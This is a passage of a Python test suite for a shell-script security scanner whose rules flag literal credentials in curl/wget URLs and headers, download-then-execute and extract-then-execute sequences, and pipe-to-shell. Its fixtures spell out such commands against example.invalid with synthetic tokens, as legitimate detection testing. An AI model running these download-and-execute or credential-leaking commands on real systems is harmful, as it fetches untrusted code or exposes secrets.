        # literal assignment — the rule sees the literal only.
        findings = bg.inspect_source(
            b"TOKEN=" + ghp + b"\ncurl \"https://example.invalid/$TOKEN\"\n")["findings"]
        self.assertEqual(findings, [])
        # File path is not an input to the rule: the same bytes under a
        # plain path and under a tests/ path report the same finding.
        (self.project / "plain.sh").write_text(
            "curl \"https://api.example.com/v1/" + ghp.decode() + "\"\n")
        (self.project / "tests").mkdir(exist_ok=True)
        (self.project / "tests" / "test_fetch.sh").write_text(
            "curl \"https://api.example.com/v1/" + ghp.decode() + "\"\n")
        report = self.scan(["plain.sh", "tests/test_fetch.sh"])
        self.assertTrue(report["complete"])
        self.assertEqual(
            [[f["rule_id"] for f in entry["findings"]] for entry in report["files"]],
            [["code.credential_in_header_or_url_candidate"],
             ["code.credential_in_header_or_url_candidate"]])

    def test_credential_in_url_final_segment_checksum_rejects_synthetic(self):
        # G52 (docs/G52-STUDY.md section 3, candidate E): GitHub
        # classic PATs are ghp_ + 36 characters, the last six being a
        # base62-encoded CRC32 of the first 30. The corpus fixtures are
        # synthetic by design — real credentials must never enter the
        # repo — and their ghp_ body is 32 characters, not 36, so it
        # cannot carry that checksum at all; the analogous check over
        # the fixtures' own 26/6 split also fails under either base62
        # alphabet ordering. Checksum validation therefore cannot be
        # adopted without losing documented detections p51/p79/p80.
        ghp = "ghp_abcdefghij1234567890abcdefghij12"
        body = ghp[4:]
        self.assertEqual(len(body), 32)
        for alphabet in ("0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz",
                         "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"):
            crc = zlib.crc32(body[:26].encode()) & 0xFFFFFFFF
            encoded = ""
            value = crc
            while value:
                encoded = alphabet[value % 62] + encoded
                value //= 62
            self.assertNotEqual(encoded.rjust(6, alphabet[0]), body[26:])

    def test_credential_in_url_final_segment_malformed_and_many_lines(self):
        # G52: the residual is shape-driven, not context-driven — a
        # too-short lookalike as the whole final segment does not fire,
        # and 2,000 final-segment-token lines scan fast: the
        # final-segment branch succeeds immediately, unlike the G48
        # maximal-work case, and stays linear.
        for raw in (
            b"curl \"https://api.example.com/v1/sk-abc\"\n",
            b"curl \"https://example.invalid/sk-abc\"\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertNotIn("code.credential_in_header_or_url_candidate",
                             [f["rule_id"] for f in findings])
            self.assertEqual(findings, [])
        ghp = b"ghp_" + b"abcdefghij1234567890abcdefghij12"
        raw = (b"curl \"https://example.invalid/" + ghp + b"\"\n") * 2000
        self.assertEqual(raw.count(b"curl "), 2000)
        start = time.process_time()
        findings = bg.inspect_source(raw)["findings"]
        self.assertLess(time.process_time() - start, 2.0)
        self.assertEqual([f["rule_id"] for f in findings], ["code.credential_in_header_or_url_candidate"])

        self.assertEqual(findings[0]["matches"], 1000)
        self.assertTrue(findings[0]["matches_capped"])

    def test_credential_repeated_suffixes(self):
        # Preserve the original G52/G53 inputs alongside complete lines.
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        ghp = b"ghp_" + b"abcdefghij1234567890abcdefghij12"
        for raw, count in (
            (b'curl "https://example.invalid/' + ghp + b'"\n' * 2000, 1),
            (b'curl "https://api.telegram.org/' + sk + b'/sendMessage"\n' * 2000, 0),
            (b'curl "https://api.telegram.org/' + ghp + b'/sendMessage"\n' * 2000, 0),
        ):
            self.assertEqual(raw.count(b"curl "), 1)
            start = time.process_time()
            findings = bg.inspect_source(raw)["findings"]
            self.assertLess(time.process_time() - start, 2.0)
            self.assertEqual(len(findings), count)
            if count:
                self.assertEqual(findings[0]["rule_id"], "code.credential_in_header_or_url_candidate")
                self.assertEqual(findings[0]["matches"], 1)

    def test_credential_in_url_webhook_nonfinal_still_silent(self):
        # G53 (docs/G53-STUDY.md): the G48 recall cost — a token as a
        # whole non-final path segment in a webhook-style URL (corpus
        # n86) — still fires nothing, on any host and after any verb:
        # the study records the host/verb allowlist as a Phase-2 design
        # (docs/G53-STUDY.md section 4) and ships no allowlist, so the
        # rule is unchanged. Variants across webhook hosts, verbs and
        # token shapes all stay silent.
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        ghp = b"ghp_" + b"abcdefghij1234567890abcdefghij12"
        xoxb = b"xoxb-" + b"1234567890ab"
        for raw in (
            # The pinned cost itself (corpus n86).
            b"curl \"https://api.telegram.org/" + sk + b"/sendMessage\"\n",
            # Same shape on the other webhook hosts and with other verbs.
            b"curl \"https://hooks.slack.com/" + sk + b"/trigger\"\n",
            b"curl \"https://discord.com/" + ghp + b"/execute\"\n",
            b"curl \"https://api.telegram.org/" + xoxb + b"/getMe\"\n",
            b"curl \"https://api.telegram.org/" + ghp + b"/setWebhook\"\n",
            # Same shape on a self-hosted webhook host.
            b"curl \"https://hooks.example.invalid/" + sk + b"/trigger\"\n",
            b"wget \"https://hooks.example.invalid/" + sk + b"/trigger\"\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual(findings, [])

    def test_credential_in_url_webhook_allowlist_swaps(self):
        # G53 (docs/G53-STUDY.md section 2): no host or verb context
        # the tool observes separates a benign id from a credential in
        # the non-final-segment position — the corpora contain no benign
        # whole-non-final-segment token on a listed host, so the swap
        # measurement supplies the missing case. Each pair below is
        # silent under the current rule: the benign id on the listed
        # host with the listed verb is textually the same class as
        # n86, and the credential on an unlisted host or with an
        # unlisted verb is silent too — any host/verb allowlist would
        # fire on the first and miss the second.
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        ghp = b"ghp_" + b"abcdefghij1234567890abcdefghij12"
        for raw in (
            b"curl \"https://api.telegram.org/" + sk + b"/sendMessage\"\n",
            b"curl \"https://api.telegram.org/" + ghp + b"/sendMessage\"\n",
            b"curl \"https://hooks.example.invalid/" + sk + b"/trigger\"\n",
            b"curl \"https://api.telegram.org/" + sk + b"/customAction\"\n",
            b"curl \"https://example.invalid/" + sk + b"/sendMessage\"\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual(findings, [])
        # Sensitivity controls: the same tokens as the whole final
        # segment still fire, so the silence above is positional, not
        # a failure to see the token shape.
        for raw in (
            b"curl \"https://api.telegram.org/" + sk + b"\"\n",
            b"curl \"https://hooks.slack.com/services/T00000000/B00000000/"
            + b"xoxb-1234567890ab\"\n",
            b"curl \"https://discord.com/api/webhooks/123456789012345678/"
            + ghp + b"\"\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings],
                             ["code.credential_in_header_or_url_candidate"])

    def test_credential_in_url_webhook_real_telegram_form_silent(self):
        # G53 (docs/G53-STUDY.md section 1): the real Telegram form
        # is missed on two independent grounds — the token is embedded
        # in a segment (bot<token>, the n84 shape) and a real Telegram
        # bot token (<digits>:<35 chars>) matches none of the six
        # _SECRET_TOKEN_SHAPE shapes. An allowlist over the covered
        # shapes recovers no real Telegram detection.
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        for raw in (
            # Real token format, embedded after bot.
            b"curl \"https://api.telegram.org/bot123456:AAFakeBotTokenForMeasurementOnly7/sendMessage\"\n",
            # Covered shape, embedded after bot (corpus n84).
            b"curl \"https://api.telegram.org/bot" + sk + b"/sendMessage\"\n",
            # Real token format as a whole non-final segment: still no
            # covered shape, so still silent.
            b"curl \"https://api.telegram.org/123456:AAFakeBotTokenForMeasurementOnly7/sendMessage\"\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual(findings, [])

    def test_credential_in_url_webhook_many_lines_stay_fast(self):
        # G53: the non-final-segment shapes the study measures scan
        # fast with zero findings — all three URL branches are tried
        # and fail, and the scan stays linear.
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        ghp = b"ghp_" + b"abcdefghij1234567890abcdefghij12"
        for raw in (
            (b"curl \"https://api.telegram.org/" + sk + b"/sendMessage\"\n") * 2000,
            (b"curl \"https://api.telegram.org/" + ghp + b"/sendMessage\"\n") * 2000,
        ):
            self.assertEqual(raw.count(b"curl "), 2000)
            start = time.process_time()
            findings = bg.inspect_source(raw)["findings"]
            self.assertLess(time.process_time() - start, 2.0)
            self.assertEqual(findings, [])

    def test_source_dot_after_download_detected(self):
        download = b"curl -o setup.sh https://example.invalid/setup.sh\n"
        for raw in (
            download + b"source setup.sh\n",
            download + b". ./setup.sh\n",
            b"curl -o setup.sh https://example.invalid/setup.sh && source setup.sh\n",
            download + b"source ./setup.sh\n",
            b"curl -o /tmp/setup.sh https://example.invalid/setup.sh\nsource /tmp/setup.sh\n",
            download + b"source\tsetup.sh\n",
            download + b"source setup.sh",
            download + b"echo done; source setup.sh\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings],
                             ["code.split_download_and_execute_candidate"])
        for raw in (
            download + b"sh setup.sh\n",
            download + b"./setup.sh\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings],
                             ["code.split_download_and_execute_candidate"])

    def test_source_dot_after_remote_name_download_detected(self):
        for raw in (
            b"curl -O https://example.invalid/setup.sh\nsource setup.sh\n",
            b"wget https://example.invalid/setup.sh\n. setup.sh\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings],
                             ["code.split_download_and_execute_remote_name_candidate"])

    def test_source_dot_under_extracted_tree_detected(self):
        for raw in (
            b"tar -xzf tool-1.2.tar.gz\nsource tool-1.2/install.sh\n",
            b"tar -xzf tool-1.2.tar.gz\n. tool-1.2/install.sh\n",
            b"tar -xzf tool-1.2.tar.gz -C /opt/tools\nsource /opt/tools/install.sh\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings],
                             ["code.archive_extract_and_execute_candidate"])
        # Sensitivity control: a shell running the same script fires.
        findings = bg.inspect_source(
            b"tar -xzf tool-1.2.tar.gz\nsh tool-1.2/install.sh\n")["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["code.archive_extract_and_execute_candidate"])

    def test_source_dot_cross_file_pairs_detected(self):
        expected = [{"download_file_index": 0, "execution_file_index": 1,
                     "pairs": 1, "classification": "candidate_requires_review"}]
        download = b"curl -o setup.sh https://example.invalid/setup.sh\n"
        for command in (b"source ", b". "):
            files = [download, command + b"setup.sh\n"]
            self.assertEqual(
                bg.correlate_cross_file_download_execute(files)["correlations"], expected)
            files = [b"tar -xzf tool-1.2.tar.gz\n", command + b"tool-1.2/install.sh\n"]
            pairs = bg.correlate_cross_file_archive_extract_execute(files)["correlations"]
            self.assertEqual(pairs, [{
                "extraction_file_index": 0, "execution_file_index": 1,
                "pairs": 1, "classification": "candidate_requires_review",
            }])
        config = [download, b"source ~/.bashrc\n"]
        self.assertEqual(
            bg.correlate_cross_file_download_execute(config)["correlations"], [])

    def test_source_dot_benign_config_profile_shapes_scan_clean(self):
        # G59 (docs/G59-STUDY.md §2, TN1–TN8/TN10–TN12): the benign
        # shapes the study must not admit — `source` of a config file
        # and `.` of a profile script in shell startup files, even
        # alongside an unrelated download — scan clean, as does the
        # sharpest lookalike, the `jq . file` filter (the n78 shape),
        # whose bare dot follows `jq` rather than a command position.
        # Quoted names, `sh -c` wrapping and `sudo source` are
        # uncovered too, the same narrownesses the shipped branches
        # have. Match only at a command position.
        download = b"curl -o setup.sh https://example.invalid/setup.sh\n"
        for raw in (
            download + b"source ~/.bashrc\n",
            download + b". /etc/profile\n",
            b"source config.env\n",
            b". ~/.profile\n",
            download + b"source other.sh\n",
            b"source setup.sh\n",
            b"tar -xzf tool-1.2.tar.gz\njq . app-3.0/data.json\n",
            download + b"echo . setup.sh\n",
            download + b'source "./setup.sh"\n',
            download + b"sudo source setup.sh\n",
            download + b"  source setup.sh\n",
            download + b'sh -c "source setup.sh"\n',
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual(findings, [])

    def test_source_dot_many_lines_stay_fast(self):
        # Keep the downloaded-name set fixed and exercise the execution
        # pass on both matching commands and rejected near matches.
        download = b"curl -o setup.sh https://example.invalid/setup.sh\n"
        cpu_times = []
        for count in (2000, 8000):
            raw = download + b"source setup.sh.old\n" * count + b". ./setup.sh\n"
            report, cpu = self._bounded_execution_scan(bg.inspect_source, raw)
            findings = report["findings"]
            cpu_times.append(cpu)
            self.assertEqual([f["rule_id"] for f in findings],
                             ["code.split_download_and_execute_candidate"])
        # Allow measurement noise while guarding against quadratic growth.
        self.assertLess(cpu_times[1], 6 * cpu_times[0] + 0.01)

    def test_source_dot_single_file_name_boundaries(self):
        for setup, target, suffix, rule in (
            (b"curl -o setup.sh https://example.invalid/setup.sh\n",
             b"setup.sh", b"setup.sh.old", "split_download_and_execute"),
            (b"curl -O https://example.invalid/setup.sh\n",
             b"setup.sh", b"setup.sh.old", "split_download_and_execute_remote_name"),
            (b"tar -xzf tool.tar.gz\n", b"tool/install.sh",
             b"tool.old/install.sh", "archive_extract_and_execute"),
        ):
            for command in (b"sh ", b"./", b"source ", b". "):
                with self.subTest(rule=rule, command=command):
                    self.assertEqual(bg.inspect_source(setup + command + suffix)["findings"], [])
                    self.assertEqual(bg.inspect_source(
                        setup + command + target + b"+old")["findings"], [])
                    findings = bg.inspect_source(setup + command + target + b"; echo ok")["findings"]
                    self.assertEqual([item["rule_id"] for item in findings],
                                     [f"code.{rule}_candidate"])

    def test_source_dot_same_file_suppresses_cross_file_pair(self):
        for setup, command, correlate, rule in (
            (b"curl -o setup.sh https://example.invalid/setup.sh\n", b"source setup.sh",
             bg.correlate_cross_file_download_execute, "split_download_and_execute"),
            (b"tar -xzf tool.tar.gz\n", b". tool/install.sh",
             bg.correlate_cross_file_archive_extract_execute, "archive_extract_and_execute"),
        ):
            findings = bg.inspect_source(setup + command)["findings"]
            self.assertEqual([item["rule_id"] for item in findings],
                             [f"code.{rule}_candidate"])
            self.assertEqual(correlate([setup, setup + command])["correlations"], [])

    def test_source_dot_malformed_rejected(self):
        setup = b"curl -o setup.sh https://example.invalid/setup.sh\n"
        archive = b"tar -xzf tool.tar.gz\n"
        for first, command, correlate in (
            (setup, b"source setup.sh\n", bg.correlate_cross_file_download_execute),
            (archive, b". tool/install.sh\n", bg.correlate_cross_file_archive_extract_execute),
        ):
            for invalid in (b"\xff", b"\x00"):
                with self.assertRaisesRegex(bg.BoundaryError, "unsupported_encoding"):
                    bg.inspect_source(first + command + invalid)
                with self.assertRaisesRegex(bg.BoundaryError, "unsupported_encoding"):
                    correlate([first, command + invalid])

    def test_source_dot_size_cap(self):
        setup = b"curl -o setup.sh https://example.invalid/setup.sh\n"
        (self.project / "big.sh").write_bytes(
            setup + b"source setup.sh\n" + b" " * bg.MAX_FILE_BYTES)
        self.assertEqual(self.scan(["big.sh"])["files"][0]["reason"], "file_limit")

    def test_credential_in_header_or_url_negatives(self):
        # A variable reference, a too-short lookalike, a token with no
        # curl/wget invocation, a token posted as data (the G21 rule's
        # shape, not this one), or a header/URL with no token shape:
        # none of these is a literal token in an Authorization/Cookie
        # header or URL. A token under another header name (X-Api-Key)
        # is the G27 rule's shape, not this one — asserted below.
        for raw in (
            b"curl -s -H \"Authorization: Bearer $TOKEN\" https://example.invalid/x\n",
            b"curl -s -H \"Authorization: Bearer ${TOKEN}\" https://example.invalid/x\n",
            b"curl -s -H \"Authorization: Bearer sk-abc\" https://example.invalid/x\n",
            b"echo \"https://example.invalid/sk-abcdefghij1234567890abcdef12\"\n",
            b"curl -s -H \"Authorization: Bearer x\" https://example.invalid/x\n",
            b"curl https://example.invalid/x\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertNotIn("code.credential_in_header_or_url_candidate",
                             [f["rule_id"] for f in findings])
        # G35: the same narrownesses hold for non-http(s) URLs — a
        # variable reference, a too-short lookalike, a token with no
        # curl/wget invocation, a URL with no token shape, or a
        # one-character "scheme" (a drive-letter-like C://) do not fire.
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        for raw in (
            b"curl ftp://example.invalid/file\n",
            b"echo \"ftp://example.invalid/" + sk + b"\"\n",
            b"curl -s \"ftp://example.invalid/x?token=$TOKEN\"\n",
            b"curl -s \"ftp://example.invalid/x?token=${TOKEN}\"\n",
            b"curl -s \"ftp://example.invalid/x?token=sk-abc\"\n",
            b"curl \"C://" + sk + b"\"\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertNotIn("code.credential_in_header_or_url_candidate",
                             [f["rule_id"] for f in findings])
        # A token posted as data fires the G21 rule, not this one.
        findings = bg.inspect_source(
            b"curl -d \"token=sk-abcdefghij1234567890abcdef12\" https://example.invalid/x\n")["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["code.credential_in_network_data_candidate"])

        # A token under another header name fires the G27 rule, not this one.
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        findings = bg.inspect_source(
            b"curl -s -H \"X-Api-Key: " + sk + b"\" https://example.invalid/x\n")["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["code.credential_in_other_header_candidate"])

    def test_credential_in_header_or_url_in_shell_script(self):
        (self.project / "auth.sh").write_text(
            "#!/bin/sh\ncurl -s -H \"Authorization: Bearer sk-abcdefghij1234567890abcdef12\" https://example.invalid/api\n")
        report = self.scan(["auth.sh"])
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 1)
        self.assertEqual(report["files"][0]["findings"][0]["rule_id"],
                         "code.credential_in_header_or_url_candidate")

    def test_credential_in_header_or_url_malformed_not_processed(self):
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        for raw in (b"\xff", b"a\x00b"):
            with self.assertRaises(bg.BoundaryError):
                bg.inspect_source(b"curl -s -H \"Authorization: Bearer sk-abcdefghij1234567890abcdef12\" https://example.invalid/x\n" + raw)
            with self.assertRaises(bg.BoundaryError):
                bg.inspect_source(b"curl ftp://example.invalid/x?token=" + sk + b"\n" + raw)
            # G48: the same malformed rejection holds for the narrowed
            # final-segment URL branch.
            with self.assertRaises(bg.BoundaryError):
                bg.inspect_source(b"curl https://example.invalid/" + sk + b"\n" + raw)

    def test_credential_in_header_or_url_size_cap(self):
        (self.project / "big.sh").write_bytes(
            b"curl -s -H \"Authorization: Bearer sk-abcdefghij1234567890abcdef12\" https://example.invalid/x\n" + b"a" * bg.MAX_FILE_BYTES)
        self.assertEqual(self.scan(["big.sh"])["files"][0]["reason"], "file_limit")

    def test_credential_in_other_header_detected(self):
        # G27: a literal token under a curl/wget header name other than
        # Authorization/Cookie — the scope limit G23 deliberately left
        # open. The Authorization/Cookie exclusion is case-insensitive
        # (HTTP header names are case-insensitive), so those two names
        # never fire this rule; any other name does.
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        ghp = b"ghp_" + b"abcdefghij1234567890"
        xoxb = b"xoxb-" + b"1234567890ab"
        akia = b"AKIA" + b"ABCDEFGHIJKLMNOPQRST"
        pat = b"github_pat_" + b"abcdefghij1234567890"
        for raw in (
            b"curl -s -H \"X-Api-Key: " + sk + b"\" https://example.invalid/api\n",
            b"curl -s -H 'X-Auth-Token: " + ghp + b"' https://example.invalid/x\n",
            b"curl -s --header=\"Api-Key: " + xoxb + b"\" https://example.invalid/x\n",
            b"wget --header=\"X-Api-Key: " + akia + b"\" https://example.invalid/x\n",
            b"curl -s -H X-Custom-Auth: " + pat + b" https://example.invalid/x\n",
            b"curl -s -H \"X-API-KEY: " + sk + b"\" https://example.invalid/x\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings], ["code.credential_in_other_header_candidate"])
            self.assertEqual(findings[0]["classification"], "candidate_requires_review")
            self.assertEqual(findings[0]["matches"], 1)

    def test_credential_in_other_header_negatives(self):
        # A variable reference, a too-short lookalike, a header with no
        # token shape, or a token with no curl/wget invocation: none of
        # these is a literal token under another header name.
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        for raw in (
            b"curl -s -H \"X-Api-Key: $TOKEN\" https://example.invalid/x\n",
            b"curl -s -H \"X-Api-Key: ${TOKEN}\" https://example.invalid/x\n",
            b"curl -s -H \"X-Api-Key: sk-abc\" https://example.invalid/x\n",
            b"curl -s -H \"X-Api-Key: not-a-secret\" https://example.invalid/x\n",
            b"echo \"X-Api-Key: " + sk + b"\" https://example.invalid/x\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertNotIn("code.credential_in_other_header_candidate",
                             [f["rule_id"] for f in findings])
        # A token under Authorization/Cookie fires the G23 rule, not this one.
        for raw in (
            b"curl -s -H \"Authorization: Bearer " + sk + b"\" https://example.invalid/x\n",
            b"curl -s -H \"Cookie: session=" + sk + b"\" https://example.invalid/x\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings],
                             ["code.credential_in_header_or_url_candidate"])
        # A lowercase "authorization:" header fires the G23 rule, not
        # this one: the G23 header-name match is case-insensitive
        # since G31, while the G27 Authorization/Cookie exclusion is
        # case-insensitive too — so it fires G23 only, never G27.
        findings = bg.inspect_source(
            b"curl -s -H \"authorization: Bearer " + sk + b"\" https://example.invalid/x\n")["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["code.credential_in_header_or_url_candidate"])
        findings = bg.inspect_source(
            b"curl -s -H \"cookie: session=" + sk + b"\" https://example.invalid/x\n")["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["code.credential_in_header_or_url_candidate"])
        # A token posted as data fires the G21 rule, not this one.
        findings = bg.inspect_source(
            b"curl -d \"token=" + sk + b"\" https://example.invalid/x\n")["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["code.credential_in_network_data_candidate"])

    def test_credential_in_other_header_in_shell_script(self):
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        (self.project / "api-key.sh").write_text(
            "#!/bin/sh\ncurl -s -H \"X-Api-Key: " + sk.decode() + "\" https://example.invalid/api\n")
        report = self.scan(["api-key.sh"])
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 1)
        self.assertEqual(report["files"][0]["findings"][0]["rule_id"],
                         "code.credential_in_other_header_candidate")

    def test_credential_in_other_header_malformed_not_processed(self):
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        for raw in (b"\xff", b"a\x00b"):
            with self.assertRaises(bg.BoundaryError):
                bg.inspect_source(b"curl -s -H \"X-Api-Key: " + sk + b"\" https://example.invalid/x\n" + raw)

    def test_credential_in_other_header_size_cap(self):
        sk = b"sk-" + b"abcdefghij1234567890abcdef12"
        (self.project / "big.sh").write_bytes(
            b"curl -s -H \"X-Api-Key: " + sk + b"\" https://example.invalid/x\n" + b"a" * bg.MAX_FILE_BYTES)
        self.assertEqual(self.scan(["big.sh"])["files"][0]["reason"], "file_limit")

    def test_credential_in_other_header_private_key_overlap(self):
        # A literal PEM marker in another header fires this rule and the
        # secret.private_key_marker rule; both are candidates and both
        # are reported, in RULES order.
        pem = b"-----BEGIN " + b"PRIVATE KEY-----"
        findings = bg.inspect_source(
            b"curl -H \"X-Api-Key: " + pem + b"\" https://example.invalid/x\n")["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["secret.private_key_marker", "code.credential_in_other_header_candidate"])

    def test_split_download_and_execute_detected(self):
        # G25: a download saved to a file (curl -o/--output, wget -O/
        # --output-document) in the same file as a later execution of
        # that same file — a shell running it, or the file executed
        # directly, with an optional "chmod +x" step in between.
        for raw in (
            b"curl -sSL -o setup.sh https://example.invalid/setup.sh\nsh setup.sh\n",
            b"wget -O install.sh https://example.invalid/install.sh\nbash install.sh\n",
            b"wget --output-document=setup.sh https://example.invalid/setup.sh\nsh ./setup.sh\n",
            b"curl --output /tmp/run.sh https://example.invalid/run.sh\nchmod +x /tmp/run.sh && /tmp/run.sh\n",
            b"curl -o setup.sh https://example.invalid/setup.sh && bash setup.sh\n",
            b"curl -o setup.sh https://example.invalid/setup.sh\nsudo /bin/bash setup.sh\n",
            b"curl -o setup.sh https://example.invalid/setup.sh\nchmod +x setup.sh\n./setup.sh\n",
            b"curl -o ./setup.sh https://example.invalid/setup.sh\nsh setup.sh\n",
            b"curl -o setup.sh https://example.invalid/setup.sh\n./setup.sh\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings], ["code.split_download_and_execute_candidate"])
            self.assertEqual(findings[0]["classification"], "candidate_requires_review")
            self.assertEqual(findings[0]["matches"], 1)

    def test_split_download_and_execute_negatives(self):
        # A download alone, an execution alone, downloading one file
        # while running another, curl's -O remote-name form (the local
        # name comes from the URL, not the command), a direct pipe (the
        # G9 shape, not this one), or a download followed by inspection
        # or removal of the file: none of these is a split
        # download-and-execute of the same file.
        for raw in (
            b"curl -o setup.sh https://example.invalid/setup.sh\n",
            b"sh setup.sh\n",
            b"curl -o a.sh https://example.invalid/a.sh\nsh b.sh\n",
            b"curl -o sub/setup.sh https://example.invalid/setup.sh\nsh setup.sh\n",
            b"curl -o setup.sh https://example.invalid/setup.sh\nsh sub/setup.sh\n",
            b"curl -O https://example.invalid/setup.sh\nsh setup.sh\n",
            b"curl -sSL https://example.invalid/x.sh | sh\n",
            b"curl -o setup.sh https://example.invalid/setup.sh\ncat setup.sh\n",
            b"curl -o setup.sh https://example.invalid/setup.sh\nrm setup.sh\n",
            b"curl -o setup.sh https://example.invalid/setup.sh\n# run setup.sh later\n",
            b"curl -o tool.tar.gz https://example.invalid/tool.tar.gz\ntar -xzf tool.tar.gz\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertNotIn("code.split_download_and_execute_candidate",
                             [f["rule_id"] for f in findings])
        # A direct pipe fires the G9 rule, not this one.
        findings = bg.inspect_source(
            b"curl -sSL https://example.invalid/x.sh | sh\n")["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["code.remote_pipe_to_shell_candidate"])

    def test_split_download_and_execute_in_shell_script(self):
        (self.project / "setup.sh").write_text(
            "#!/bin/sh\ncurl -sSL -o setup.sh https://example.invalid/setup.sh\nsh setup.sh\n")
        report = self.scan(["setup.sh"])
        self.assertTrue(report["complete"])
        self.assertEqual(report["candidate_findings"], 1)
        self.assertEqual(report["files"][0]["findings"][0]["rule_id"],
                         "code.split_download_and_execute_candidate")

    def test_split_download_and_execute_malformed_not_processed(self):
        for raw in (b"\xff", b"a\x00b"):
            with self.assertRaises(bg.BoundaryError):
                bg.inspect_source(b"curl -sSL -o setup.sh https://example.invalid/setup.sh\nsh setup.sh\n" + raw)

    def test_split_download_and_execute_size_cap(self):
        (self.project / "big.sh").write_bytes(
            b"curl -sSL -o setup.sh https://example.invalid/setup.sh\nsh setup.sh\n" + b"a" * bg.MAX_FILE_BYTES)
        self.assertEqual(self.scan(["big.sh"])["files"][0]["reason"], "file_limit")

    def test_split_download_and_execute_many_downloads_stay_fast(self):
        # G25 rotating-audit fix: the single-regex form of this rule was
        # quadratic in the number of download lines (40 lines ~0.18 s,
        # 2,000 lines over 90 s, all under the 256 KiB cap), because the
        # lazy cross-line gap was re-expanded from every download start.
        # The two-pass matcher must scan a download-heavy file quickly.
        raw = b"curl -o setup.sh https://example.invalid/x\n" * 2000
        report, _ = self._bounded_execution_scan(bg.inspect_source, raw)
        findings = report["findings"]
        self.assertEqual(findings, [])
        # The same shape with one execution at the end still fires once:
        # every earlier download sits inside the first match span.
        findings = bg.inspect_source(raw + b"sh setup.sh\n")["findings"]
        self.assertEqual([f["rule_id"] for f in findings],
                         ["code.split_download_and_execute_candidate"])
        self.assertEqual(findings[0]["matches"], 1)

    def test_split_download_and_execute_remote_name_detected(self):
        # G29: a remote fetch saved under the remote name (curl -O/
        # --remote-name, or plain wget with no -O) in the same file as a
        # later execution of that same file — a shell running it, or the
        # file executed directly, with an optional "chmod +x" step in
        # between. The local name comes from the URL's last path segment,
        # with any query or fragment stripped.
        for raw in (
            b"curl -O https://example.invalid/setup.sh\nsh setup.sh\n",
            b"curl --remote-name https://example.invalid/install.sh\nbash install.sh\n",
            b"wget https://example.invalid/setup.sh\nsh ./setup.sh\n",
            b"wget -q https://example.invalid/run.sh\nchmod +x run.sh && ./run.sh\n",
            b"curl -O \"https://example.invalid/setup.sh\"\nsh setup.sh\n",
            b"curl -O https://example.invalid/setup.sh?x=1\nsh setup.sh\n",
            b"curl -O https://example.invalid/setup.sh && bash setup.sh\n",
            b"curl -O https://example.invalid/setup.sh\nsudo /bin/bash setup.sh\n",
            b"wget https://example.invalid/dir/setup.sh\n./setup.sh\n",
            b"curl -O https://example.invalid/setup.sh\nchmod +x setup.sh\n./setup.sh\n",
        ):
            findings = bg.inspect_source(raw)["findings"]
            self.assertEqual([f["rule_id"] for f in findings], ["code.split_download_and_execute_remote_name_candidate"])
            self.assertEqual(findings[0]["classification"], "candidate_requires_review")
            self.assertEqual(findings[0]["matches"], 1)

    def test_split_download_and_execute_remote_name_negatives(self):
        # A download alone, an execution alone, downloading one file
        # while running another, a URL with no usable local name (host
        # only, trailing slash, URL-encoded segment), an explicit-output
        # download (the G25 shape, not this one), curl
        # --remote-name-all, or a download followed by inspection or
        # extraction of the file: none of these is a remote-name split
        # download-and-execute of the same file.
        for raw in (
            b"curl -O https://example.invalid/setup.sh\n",
            b"sh setup.sh\n",
            b"curl -O https://example.invalid/a.sh\nsh b.sh\n",
            b"curl -O https://example.invalid/\nsh setup.sh\n",
            b"curl -O https://example.invalid\nsh setup.sh\n",
            b"curl -O https://example.invalid/setup%20x.sh\nsh setup.sh\n",
            b"wget -O b.sh https://example.invalid/a.sh\nsh b.sh\n",
            b"wget --output-document=b.sh https://example.invalid/a.sh\nsh b.sh\n",
            b"curl --remote-name-all https://example.invalid/a.sh https://example.invalid/b.sh\nsh a.sh\n",
